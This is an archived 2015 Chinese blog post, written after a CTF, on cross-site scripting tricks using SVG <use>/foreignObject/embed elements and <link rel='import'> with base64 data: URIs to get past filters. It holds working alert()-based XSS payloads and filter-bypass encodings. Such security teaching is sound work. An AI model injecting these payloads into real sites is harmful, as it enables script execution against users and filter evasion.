---
title: xss link&svg黑魔法
author: LoRexxar
blog_name: LoRexxar's Blog
blog_url: https://lorexxar.cn/
source_url: https://lorexxar.cn/2015/11/19/xss-link
published_at: '2015-11-19'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- LoRexxar
- hexo-blog
- Blogs
- xss
summary: 在搞rctf的时候，无意间搜到了一些黑魔法，link and svg标签的奇效…
license: 版权归原作者所有
content_hash: sha256:cf86f506e1aa1eceb217f0e9a301001f11bcf796bce071a86b9e2e736f36939a
---

> **原文标题**：xss link&svg黑魔法
> **作者 / 博客**：LoRexxar（[LoRexxar's Blog](https://lorexxar.cn/)）
> **原文链接**：<https://lorexxar.cn/2015/11/19/xss-link>
> **发布日期**：2015-11-19 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

在搞rctf的时候，无意间搜到了一些黑魔法，link and svg标签的奇效…

# svg

对于svg，之前一直知道的仅仅只有svg可以不用交互，这样js伪协议和类似于

````
```
<svg>
<use xlink:href='external.svg#rectangle' />
</svg>
````

如果存在external.svg，而且其中存在这样的代码

```arduino
<svg id="rectangle" xmlns="http://www.w3.org/2000/svg"
xmlns:xlink="http://www.w3.org/1999/xlink"
width="100" height="100">
<a xlink:href="javascript:alert(location)">
<rect x="0" y="0" width="100" height="100" />
</a>
</svg>
```

这样就会出现100*100的黑块，点击就会弹窗，但是事实上并没有这么简单，上面的payload其实改成这样：

```xml
<svg>
<use xlink:href="data:image/svg+xml;base64,
PHN2ZyBpZD0icmVjdGFuZ2xlIiB4bWxucz0iaHR0cDo
vL3d3dy53My5vcmcvMjAwMC9zdmciIHhtbG5zOnhsaW
5rPSJodHRwOi8vd3d3LnczLm9yZy8xOTk5L3hsaW5rI
iAgICB3aWR0aD0iMTAwIiBoZWlnaHQ9IjEwMCI+DQo8
YSB4bGluazpocmVmPSJqYXZhc2NyaXB0OmFsZXJ0KGx
vY2F0aW9uKSI+PHJlY3QgeD0iMCIgeT0iMCIgd2lkdG
g9IjEwMCIgaGVpZ2h0PSIxMDAiIC8+PC9hPg0KPC9zd
mc+#rectangle" />
</svg>
```

这样就不用存在别的svg文件，就可以执行所需要的js代码完成xss。
但是这样仍然需要点击才能出发xss。
然而在svg中支持

```apache
<foreignObject>
```

这样的标签,包括

```apache
<embed>
```

所以上面的payload就可以改成

```xml
<svg id="rectangle"
xmlns="http://www.w3.org/2000/svg"
xmlns:xlink="http://www.w3.org/1999/xlink"
width="100" height="100">

<script>alert(1)</script>

<foreignObject width="100" height="50"
requiredExtensions="http://www.w3.org/1999/xhtml">

<embed xmlns="http://www.w3.org/1999/xhtml"
src="javascript:alert(location)" />

</foreignObject>
</svg>
```

base64一下就是

```xml
<svg>
<use xlink:href="data:image/svg+xml;base64,
PHN2ZyBpZD0icmVjdGFuZ2xlIiB4bWxucz0iaHR0cD
ovL3d3dy53My5vcmcvMjAwMC9zdmciIHhtbG5zOnhs
aW5rPSJodHRwOi8vd3d3LnczLm9yZy8xOTk5L3hsaW
5rIiAgICB3aWR0aD0iMTAwIiBoZWlnaHQ9IjEwMCI+
PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg0KIDxmb3
JlaWduT2JqZWN0IHdpZHRoPSIxMDAiIGhlaWdodD0i
NTAiDQogICAgICAgICAgICAgICAgICAgcmVxdWlyZW
RFeHRlbnNpb25zPSJodHRwOi8vd3d3LnczLm9yZy8x
OTk5L3hodG1sIj4NCgk8ZW1iZWQgeG1sbnM9Imh0dH
A6Ly93d3cudzMub3JnLzE5OTkveGh0bWwiIHNyYz0i
amF2YXNjcmlwdDphbGVydChsb2NhdGlvbikiIC8+DQ
ogICAgPC9mb3JlaWduT2JqZWN0Pg0KPC9zdmc+#rectangle" />
</svg>
```

# link

在这次比赛的writeup中见到的是这样的link标签，比上面的方式好用很多，因为可以bypass最新版chrome。
payload大概是长这样的

```routeros
<link rel="import" href="data:text/html;base64,PHNjcmlwdD5kZWxldGUgYWxlcnQ7YWxlcnQoIkhlbGxvIik7PC9zY3JpcHQ+">
```

href的地方本身就是可以插入js代码的，但是通过base64加密，可以bypass各种奇怪的过滤

这里很多用到了data类型的url，然而还有各种姿势

```haskell
data:,<文本数据>
data:text/plain,<文本数据>
data:text/html,<HTML代码>
data:text/html;base64,<base64编码的HTML代码>
data:text/css,<CSS代码>
data:text/css;base64,<base64编码的CSS代码>
data:text/javascript,<Javascript代码>
data:text/javascript;base64,<base64编码的Javascript代码>
data:image/gif;base64,base64编码的gif图片数据
data:image/png;base64,base64编码的png图片数据
data:image/jpeg;base64,base64编码的jpeg图片数据
data:image/x-icon;base64,base64编码的icon图片数据
```
